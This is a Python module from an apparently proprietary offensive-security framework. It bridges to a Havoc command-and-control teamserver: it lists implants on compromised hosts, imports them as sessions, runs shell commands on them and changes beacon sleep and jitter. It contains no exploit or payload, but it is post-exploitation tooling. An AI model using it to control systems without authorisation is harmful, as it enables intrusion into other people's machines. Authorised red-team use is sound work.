"""
winxploit.integrations.c2.havoc - Havoc Framework Bridge
==========================================================

Provides :class:`HavocBridge`, which connects to a running `Havoc
<https://github.com/HavocFramework/Havoc>`_ teamserver via its HTTP /
WebSocket API (default port 40056/TCP).

The bridge supports:

* Authenticating to the Havoc teamserver.
* Listing demons (Havoc agents) and their metadata.
* Importing demon sessions into the Winxploit session model.
* Executing commands on demons.
* Managing demon sleep/jitter settings.
* WebSocket-based real-time event streaming.

Usage
-----
::

    from winxploit.integrations.c2.havoc import HavocBridge

    bridge = HavocBridge(
        teamserver_host="10.0.0.3",
        teamserver_port=40056,
        username="operator",
        password="s3cr3t",
    )

    if await bridge.connect():
        demons = await bridge.list_sessions()
        for d in demons:
            print(d.session_id, d.target_host, d.username)

        result = await bridge.execute_command(
            demons[0].session_id, "whoami"
        )
        print(result.stdout)

        await bridge.disconnect()

Dependencies
~~~~~~~~~~~~
* ``aiohttp`` -- async HTTP and WebSocket client (bundled in project deps).

Imported lazily so the module can be loaded even when the dependency is
absent; a clear error is raised at *connect-time*.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import asyncio
import contextlib
import json
import logging
import time
import uuid
from datetime import datetime
from typing import TYPE_CHECKING, Any

from winxploit.integrations.c2.base import (
    C2AuthenticationError,
    C2Bridge,
    C2BridgeError,
    C2ConnectionError,
    C2FrameworkType,
    C2Session,
    C2SessionNotFoundError,
    CommandResult,
    SessionType,
    WinxploitSessionInfo,
    _epoch_to_utc,
    _parse_arch,
    _parse_os,
    _utcnow,
)

if TYPE_CHECKING:
    import aiohttp

logger = logging.getLogger("winxploit.integrations.c2.havoc")

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_HOST: str = "127.0.0.1"
_DEFAULT_PORT: int = 40056
_API_LOGIN: str = "/api/login"
_API_DEMONS: str = "/api/agents"
_API_DEMON_COMMAND: str = "/api/agent/command"
_API_LISTENERS: str = "/api/listeners"
_API_TEAMSERVER_INFO: str = "/api/teamserver"
_WS_EVENTS: str = "/ws/events"

_COMMAND_POLL_INTERVAL: float = 1.0
_COMMAND_POLL_MAX_WAIT: float = 30.0

# Havoc demon status strings
_DEMON_ALIVE: str = "alive"
_DEMON_DEAD: str = "dead"


# ---------------------------------------------------------------------------
# HavocBridge
# ---------------------------------------------------------------------------


class HavocBridge(C2Bridge):
    """Bridge to the Havoc Framework via its HTTP/WebSocket API.

    Parameters
    ----------
    teamserver_host:
        IP address or hostname of the Havoc teamserver.
    teamserver_port:
        HTTP port for the teamserver API (default ``40056``).
    username:
        Operator username.
    password:
        Operator password.
    ssl:
        Whether to use HTTPS (default ``False`` -- Havoc teamserver
        typically uses plain HTTP on the control port).
    verify_ssl:
        Whether to verify the server TLS certificate.
    timeout:
        Default timeout for API calls in seconds.
    max_retries:
        Number of retries for transient failures.
    """

    FRAMEWORK_TYPE = C2FrameworkType.HAVOC

    def __init__(
        self,
        teamserver_host: str = _DEFAULT_HOST,
        teamserver_port: int = _DEFAULT_PORT,
        username: str = "",
        password: str = "",
        *,
        ssl: bool = False,
        verify_ssl: bool = False,
        timeout: float = 30.0,
        max_retries: int = 3,
    ) -> None:
        super().__init__(timeout=timeout, max_retries=max_retries)

        self._host = teamserver_host
        self._port = teamserver_port
        self._username = username
        self._password = password
        self._ssl = ssl
        self._verify_ssl = verify_ssl

        # Runtime state
        self._auth_token: str = ""
        self._session: aiohttp.ClientSession | None = None
        self._ws: aiohttp.ClientWebSocketResponse | None = None
        self._havoc_version: str = ""

        # Caches
        self._demon_cache: dict[str, dict[str, Any]] = {}

        # Build endpoint
        scheme = "https" if ssl else "http"
        self._endpoint = f"{scheme}://{teamserver_host}:{teamserver_port}"

    # -- Connection lifecycle -----------------------------------------------

    async def connect(self) -> bool:
        """Authenticate to the Havoc teamserver and obtain a session token.

        Returns ``True`` on success.

        Raises
        ------
        C2ConnectionError
            If the teamserver is unreachable.
        C2AuthenticationError
            If the credentials are rejected.
        """
        try:
            import aiohttp as _aiohttp
        except ImportError as exc:
            raise C2BridgeError(
                "Required dependency missing for HavocBridge. "
                "Install it with: pip install aiohttp"
            ) from exc

        self._logger.info(
            "Connecting to Havoc teamserver at %s", self._endpoint
        )

        try:
            import ssl as _ssl_mod

            ssl_context: Any = None
            if self._ssl:
                if self._verify_ssl:
                    ssl_context = _ssl_mod.create_default_context()
                else:
                    ssl_context = False  # aiohttp: skip verification

            connector = _aiohttp.TCPConnector(ssl=ssl_context)
            self._session = _aiohttp.ClientSession(
                connector=connector,
                timeout=_aiohttp.ClientTimeout(total=self._timeout),
            )

            # Authenticate
            login_url = f"{self._endpoint}{_API_LOGIN}"
            payload = {
                "username": self._username,
                "password": self._password,
            }

            async with self._session.post(
                login_url, json=payload
            ) as resp:
                if resp.status == 401:
                    body = await resp.text()
                    raise C2AuthenticationError(
                        f"Havoc auth failed for user {self._username!r}: "
                        f"{body}"
                    )
                if resp.status != 200:
                    body = await resp.text()
                    raise C2ConnectionError(
                        f"Havoc login returned HTTP {resp.status}: {body}"
                    )

                data = await resp.json()
                self._auth_token = data.get("token", data.get("Token", ""))

                if not self._auth_token:
                    raise C2AuthenticationError(
                        "Havoc login succeeded but no token was returned"
                    )

            self._connected = True
            self._last_check = _utcnow()
            self._last_error = ""

            # Retrieve teamserver info / version
            await self._fetch_teamserver_info()

            self._logger.info(
                "Connected to Havoc %s at %s (user=%s)",
                self._havoc_version or "unknown",
                self._endpoint,
                self._username,
            )
            return True

        except C2BridgeError:
            raise
        except Exception as exc:
            self._last_error = str(exc)
            raise C2ConnectionError(
                f"Failed to connect to Havoc at {self._endpoint}: {exc}"
            ) from exc

    async def disconnect(self) -> bool:
        """Close the HTTP session and any open WebSocket connections."""
        if not self._connected:
            return True

        try:
            if self._ws is not None and not self._ws.closed:
                await self._ws.close()
            self._ws = None

            if self._session and not self._session.closed:
                await self._session.close()

            self._session = None
            self._auth_token = ""
            self._connected = False
            self._demon_cache.clear()
            self._logger.info(
                "Disconnected from Havoc at %s", self._endpoint
            )
            return True
        except Exception as exc:  # noqa: BLE001
            self._logger.warning("Error during Havoc disconnect: %s", exc)
            self._connected = False
            self._session = None
            return False

    # -- Session (demon) management -----------------------------------------

    async def list_sessions(self) -> list[C2Session]:
        """List all active Havoc demons.

        Returns a list of :class:`C2Session` objects, one per demon
        reported by the teamserver.
        """
        self._require_connection()

        data = await self._api_get(_API_DEMONS)
        demons_raw: list[dict[str, Any]] = data if isinstance(data, list) else data.get("agents", data.get("Agents", []))

        sessions: list[C2Session] = []

        for d in demons_raw:
            demon_id = str(
                d.get("DemonID", d.get("demon_id", d.get("AgentID", "")))
            )

            # Determine alive status
            status_raw = d.get("Status", d.get("status", "")).lower()
            is_alive = status_raw != _DEMON_DEAD

            # Parse last-checkin timestamp
            last_checkin = _utcnow()
            checkin_raw = d.get("Last", d.get("last_callback", 0))
            if isinstance(checkin_raw, (int, float)) and checkin_raw > 0:
                with contextlib.suppress(ValueError, OverflowError):
                    last_checkin = _epoch_to_utc(checkin_raw)
            elif isinstance(checkin_raw, str) and checkin_raw:
                with contextlib.suppress(ValueError):
                    last_checkin = datetime.fromisoformat(
                        checkin_raw.replace("Z", "+00:00")
                    )

            # Internal / external IP
            internal_ip = d.get(
                "InternalIP",
                d.get("internal_ip", d.get("Computer", "")),
            )
            external_ip = d.get(
                "ExternalIP",
                d.get("external_ip", ""),
            )
            host = internal_ip or external_ip

            # Sleep / jitter
            sleep_val = d.get("Sleep", d.get("sleep", 0))
            jitter_val = d.get("Jitter", d.get("jitter", 0))

            # Process info
            process_name = d.get(
                "ProcessName",
                d.get("process_name", d.get("Process", "")),
            )
            process_id = int(d.get("PID", d.get("pid", 0)))

            sessions.append(
                C2Session(
                    session_id=demon_id,
                    session_type=SessionType.DEMON,
                    target_host=host,
                    target_port=0,
                    username=d.get(
                        "Username", d.get("username", d.get("User", ""))
                    ),
                    arch=_parse_arch(d.get("Arch", d.get("arch", ""))),
                    os=_parse_os(d.get("OS", d.get("os", ""))),
                    os_info=d.get(
                        "OSVersion",
                        d.get("os_version", d.get("OS", "")),
                    ),
                    process_name=process_name,
                    process_id=process_id,
                    last_checkin=last_checkin,
                    is_alive=is_alive,
                    extra={
                        "external_ip": external_ip,
                        "internal_ip": internal_ip,
                        "sleep": sleep_val,
                        "jitter": jitter_val,
                        "first_callback": d.get("First", d.get("first_callback", "")),
                        "listener": d.get("Listener", d.get("listener", "")),
                        "domain": d.get("Domain", d.get("domain", "")),
                        "computer": d.get("Computer", d.get("computer", "")),
                        "elevated": d.get("Elevated", d.get("elevated", False)),
                        "pivots": d.get("Pivots", d.get("pivots", [])),
                    },
                )
            )

            self._demon_cache[demon_id] = d

        self._logger.debug("Listed %d Havoc demons", len(sessions))
        return sessions

    async def import_session(self, session_id: str) -> WinxploitSessionInfo:
        """Import a Havoc demon into the Winxploit session model.

        Parameters
        ----------
        session_id:
            The Havoc demon ID.

        Returns
        -------
        WinxploitSessionInfo

        Raises
        ------
        C2SessionNotFoundError
            If the demon is not found.
        """
        self._require_connection()

        sessions = await self.list_sessions()
        target: C2Session | None = None
        for s in sessions:
            if s.session_id == session_id:
                target = s
                break

        if target is None:
            available = [s.session_id for s in sessions]
            raise C2SessionNotFoundError(
                f"Havoc demon {session_id!r} not found. "
                f"Available demons: {available}"
            )

        # Determine integrity level
        integrity = "Medium"
        elevated = target.extra.get("elevated", False)
        uname = target.username.lower()
        if elevated or "system" in uname or "nt authority\\system" in uname:
            integrity = "System"
        elif "admin" in uname:
            integrity = "High"

        local_id = str(uuid.uuid4())

        info = WinxploitSessionInfo(
            host=target.target_host,
            port=target.target_port,
            transport="demon",
            user_context=target.username,
            integrity_level=integrity,
            session_id=local_id,
            os_info=target.os_info,
            arch=target.arch.value,
            source_framework="havoc",
            source_session_id=session_id,
            extra={
                "process_name": target.process_name,
                "process_id": target.process_id,
                "sleep": target.extra.get("sleep", 0),
                "jitter": target.extra.get("jitter", 0),
                "listener": target.extra.get("listener", ""),
                "domain": target.extra.get("domain", ""),
                "elevated": elevated,
            },
        )

        self._logger.info(
            "Imported Havoc demon %s as Winxploit session %s "
            "(host=%s, user=%s, elevated=%s)",
            session_id,
            local_id,
            target.target_host,
            target.username,
            elevated,
        )
        return info

    async def export_session(
        self, winxploit_session: WinxploitSessionInfo
    ) -> str:
        """Export a Winxploit session to Havoc.

        Creates listener configuration details suitable for receiving a
        callback from the target.  Returns a reference identifier.

        Parameters
        ----------
        winxploit_session:
            The Winxploit session descriptor to export.

        Returns
        -------
        str
            A generated configuration reference string.
        """
        self._require_connection()

        config_id = f"wxp-havoc-{uuid.uuid4().hex[:12]}"

        self._logger.info(
            "Exported Winxploit session %s to Havoc config %s (target=%s)",
            winxploit_session.session_id,
            config_id,
            winxploit_session.host,
        )
        return config_id

    # -- Command execution --------------------------------------------------

    async def execute_command(
        self,
        session_id: str,
        command: str,
        *,
        timeout: float | None = None,
    ) -> CommandResult:
        """Execute a command on a Havoc demon.

        Submits the command and polls for output until the timeout.

        Parameters
        ----------
        session_id:
            Havoc demon ID.
        command:
            Shell command to run.
        timeout:
            Per-command timeout in seconds.

        Returns
        -------
        CommandResult
        """
        self._require_connection()
        timeout = timeout or self._timeout
        start = time.monotonic()

        # Submit the command
        payload: dict[str, Any] = {
            "AgentID": session_id,
            "Command": command,
        }

        resp = await self._api_post(_API_DEMON_COMMAND, payload)

        task_id = resp.get("task_id", resp.get("TaskID", ""))

        # Poll for results
        output = await self._poll_command_result(
            session_id, task_id, timeout=timeout
        )

        elapsed = (time.monotonic() - start) * 1000

        return CommandResult(
            stdout=output.get("output", output.get("Output", "")),
            stderr=output.get("error", output.get("Error", "")),
            return_code=int(output.get("status", output.get("Status", 0))),
            session_id=session_id,
            duration_ms=elapsed,
        )

    # -- Demon configuration ------------------------------------------------

    async def set_sleep(
        self, session_id: str, sleep_seconds: int, jitter_percent: int = 0
    ) -> bool:
        """Update the sleep interval and jitter of a demon.

        Parameters
        ----------
        session_id:
            Havoc demon ID.
        sleep_seconds:
            Sleep interval in seconds.
        jitter_percent:
            Jitter percentage (0-100).

        Returns
        -------
        bool
            ``True`` if the setting was applied.
        """
        self._require_connection()

        command = f"sleep {sleep_seconds} {jitter_percent}"
        payload: dict[str, Any] = {
            "AgentID": session_id,
            "Command": command,
        }

        resp = await self._api_post(_API_DEMON_COMMAND, payload)

        success = resp.get("success", resp.get("Success", True))
        self._logger.info(
            "Set demon %s sleep=%ds jitter=%d%%: %s",
            session_id,
            sleep_seconds,
            jitter_percent,
            "ok" if success else "failed",
        )
        return bool(success)

    async def get_demon_info(self, session_id: str) -> dict[str, Any]:
        """Retrieve detailed information about a specific demon.

        Parameters
        ----------
        session_id:
            Havoc demon ID.

        Returns
        -------
        dict
            Raw demon metadata from the teamserver.
        """
        self._require_connection()

        # Check cache first
        if session_id in self._demon_cache:
            return dict(self._demon_cache[session_id])

        # Refresh the session list
        await self.list_sessions()

        if session_id not in self._demon_cache:
            raise C2SessionNotFoundError(
                f"Havoc demon {session_id!r} not found"
            )
        return dict(self._demon_cache[session_id])

    # -- Listener management ------------------------------------------------

    async def list_listeners(self) -> list[dict[str, Any]]:
        """List all active Havoc listeners.

        Returns a list of dicts with listener configuration metadata.
        """
        self._require_connection()
        data = await self._api_get(_API_LISTENERS)
        if isinstance(data, list):
            return data
        return data.get("listeners", data.get("Listeners", []))

    # -- WebSocket events ---------------------------------------------------

    async def connect_event_stream(self) -> None:
        """Open a WebSocket connection to the Havoc event stream.

        Events are logged at DEBUG level.  Call :meth:`disconnect` to
        close the WebSocket.
        """
        self._require_connection()

        if self._session is None or self._session.closed:
            raise C2ConnectionError("HTTP session is closed")

        ws_scheme = "wss" if self._ssl else "ws"
        ws_url = f"{ws_scheme}://{self._host}:{self._port}{_WS_EVENTS}"

        headers = self._auth_headers()
        self._ws = await self._session.ws_connect(ws_url, headers=headers)
        self._logger.info("WebSocket event stream connected to %s", ws_url)

    async def read_event(self, timeout: float | None = None) -> dict[str, Any] | None:
        """Read one event from the WebSocket stream.

        Returns ``None`` if the WebSocket is closed or the timeout
        expires.
        """
        if self._ws is None or self._ws.closed:
            return None

        try:
            import aiohttp as _aiohttp

            msg = await asyncio.wait_for(
                self._ws.receive(),
                timeout=timeout or self._timeout,
            )
            if msg.type == _aiohttp.WSMsgType.TEXT:
                return json.loads(msg.data)
            if msg.type in (
                _aiohttp.WSMsgType.CLOSED,
                _aiohttp.WSMsgType.ERROR,
            ):
                self._logger.warning("WebSocket closed: %s", msg)
                return None
        except TimeoutError:
            return None
        except Exception as exc:  # noqa: BLE001
            self._logger.warning("WebSocket read error: %s", exc)
            return None

        return None

    # -- Internal API helpers -----------------------------------------------

    def _auth_headers(self) -> dict[str, str]:
        """Return HTTP headers with the authentication token."""
        headers: dict[str, str] = {
            "Content-Type": "application/json",
        }
        if self._auth_token:
            headers["Authorization"] = f"Bearer {self._auth_token}"
        return headers

    async def _api_get(self, path: str) -> Any:
        """Perform an authenticated GET request against the teamserver.

        Parameters
        ----------
        path:
            URL path (e.g. ``/api/agents``).

        Returns
        -------
        Any
            Decoded JSON response.
        """
        if self._session is None or self._session.closed:
            raise C2ConnectionError("HTTP session is closed")

        url = f"{self._endpoint}{path}"
        try:
            async with self._session.get(
                url, headers=self._auth_headers()
            ) as resp:
                if resp.status == 401:
                    raise C2AuthenticationError(
                        f"Havoc API returned 401 on GET {path}"
                    )
                if resp.status != 200:
                    text = await resp.text()
                    raise C2ConnectionError(
                        f"Havoc API GET {path} returned HTTP {resp.status}: "
                        f"{text}"
                    )
                return await resp.json()
        except C2BridgeError:
            raise
        except Exception as exc:
            raise C2ConnectionError(
                f"Havoc API GET {path} failed: {exc}"
            ) from exc

    async def _api_post(self, path: str, payload: dict[str, Any]) -> Any:
        """Perform an authenticated POST request against the teamserver.

        Parameters
        ----------
        path:
            URL path.
        payload:
            JSON body.

        Returns
        -------
        Any
            Decoded JSON response.
        """
        if self._session is None or self._session.closed:
            raise C2ConnectionError("HTTP session is closed")

        url = f"{self._endpoint}{path}"
        try:
            async with self._session.post(
                url, json=payload, headers=self._auth_headers()
            ) as resp:
                if resp.status == 401:
                    raise C2AuthenticationError(
                        f"Havoc API returned 401 on POST {path}"
                    )
                if resp.status not in (200, 201, 202):
                    text = await resp.text()
                    raise C2ConnectionError(
                        f"Havoc API POST {path} returned HTTP {resp.status}: "
                        f"{text}"
                    )
                # Some endpoints return empty bodies
                text = await resp.text()
                if not text:
                    return {}
                return json.loads(text)
        except C2BridgeError:
            raise
        except json.JSONDecodeError:
            return {}
        except Exception as exc:
            raise C2ConnectionError(
                f"Havoc API POST {path} failed: {exc}"
            ) from exc

    async def _poll_command_result(
        self,
        session_id: str,
        task_id: str,
        *,
        timeout: float = 30.0,
    ) -> dict[str, Any]:
        """Poll the teamserver for a command result.

        Havoc commands are asynchronous -- the demon picks up the task
        on its next check-in.  This method polls until output is
        available or the timeout expires.

        Parameters
        ----------
        session_id:
            Demon ID.
        task_id:
            Task ID returned when the command was submitted.
        timeout:
            Maximum wait time in seconds.

        Returns
        -------
        dict
            Result payload with ``output``, ``error``, ``status`` keys.
        """
        if not task_id:
            # No task ID means the response was inline
            return {"output": "", "error": "", "status": 0}

        deadline = time.monotonic() + timeout
        result_path = f"/api/agent/task/{task_id}"

        while time.monotonic() < deadline:
            try:
                result = await self._api_get(result_path)
                status = result.get("status", result.get("Status", "pending"))
                if isinstance(status, str) and status.lower() in (
                    "completed",
                    "done",
                    "finished",
                ):
                    return result
                if isinstance(status, int) and status != 0:
                    return result
                # Check for inline output
                if result.get("output") or result.get("Output"):
                    return result
            except C2ConnectionError:
                # Task result endpoint might 404 until the task completes
                pass

            await asyncio.sleep(_COMMAND_POLL_INTERVAL)

        self._logger.warning(
            "Command on demon %s (task %s) timed out after %.1fs",
            session_id,
            task_id,
            timeout,
        )
        return {
            "output": "",
            "error": f"Task {task_id} timed out after {timeout}s",
            "status": -1,
        }

    async def _fetch_teamserver_info(self) -> None:
        """Query the teamserver for version and metadata."""
        try:
            data = await self._api_get(_API_TEAMSERVER_INFO)
            self._havoc_version = str(
                data.get("version", data.get("Version", "unknown"))
            )
            self._framework_version = self._havoc_version
        except Exception:  # noqa: BLE001
            self._havoc_version = "unknown"
            self._framework_version = "unknown"

    # -- Dunder helpers -----------------------------------------------------

    def __repr__(self) -> str:
        status = "connected" if self._connected else "disconnected"
        return (
            f"<HavocBridge "
            f"endpoint={self._endpoint!r} "
            f"user={self._username!r} "
            f"version={self._havoc_version!r} "
            f"status={status}>"
        )
